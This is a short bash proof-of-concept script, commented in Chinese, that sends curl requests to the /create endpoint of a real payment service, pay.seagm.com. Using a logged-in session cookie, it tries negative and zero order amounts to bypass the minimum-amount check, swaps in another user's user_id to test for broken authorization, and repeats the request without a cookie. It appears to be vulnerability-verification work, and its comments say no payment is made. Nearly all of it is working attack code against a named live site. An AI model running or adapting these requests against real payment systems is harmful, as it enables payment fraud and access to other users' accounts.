#!/usr/bin/env bash
# pay.seagm.com /create 负值/零值金额支付单（金额下限校验被绕过）
# 仅做建单验证：不打开第三方收银台、不付款。
set -u

H='https://pay.seagm.com'
UID='<UID>'                 # 与 Cookie 同用户的 uid
CJ='cookies.txt'            # 已登录会员会话（seagm_store_id）
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
PM=1333                     # App-only: seagm-gift-card

req() { # $1 = amount
  curl -sS --noproxy '*' -A "$UA" -b "$CJ" -D - -o /tmp/seagm_body.$$ \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "pay_method_id=$PM" \
    "$H/create?mch_code=seagm&user_id=$UID&amount=$1&currency=MYR"
}

echo '### [0] 阳性基线：amount=0.01 应被拒绝（证明校验确实存在）'
req 0.01 | grep -iE '^(HTTP|location)'
head -c 300 /tmp/seagm_body.$$; echo

for A in -5 -0.01 0 -5001 -99999999; do
  echo "### [P] amount=$A"
  req "$A" | grep -iE '^(HTTP|location)'
done

echo '### [N1] 负数上限对照：amount=99999999'
req 99999999 | grep -iE '^(HTTP|location)'
head -c 300 /tmp/seagm_body.$$; echo

echo '### [N2] 越权对照：把 user_id 改成他人'
sed -i.bak 's/user_id=[0-9]*/user_id=<OTHER_UID>/' /dev/null 2>/dev/null || true
curl -sS --noproxy '*' -A "$UA" -b "$CJ" -D - -o /tmp/seagm_body.$$ \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "pay_method_id=$PM" \
  "$H/create?mch_code=seagm&user_id=<OTHER_UID>&amount=-5&currency=MYR" | grep -iE '^(HTTP|location)'
head -c 300 /tmp/seagm_body.$$; echo

echo '### [N3] 无 Cookie'
curl -sS --noproxy '*' -A "$UA" -D - -o /tmp/seagm_body.$$ \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "pay_method_id=$PM" \
  "$H/create?mch_code=seagm&user_id=$UID&amount=-5&currency=MYR" | grep -iE '^(HTTP|location)'
head -c 300 /tmp/seagm_body.$$; echo
rm -f /tmp/seagm_body.$$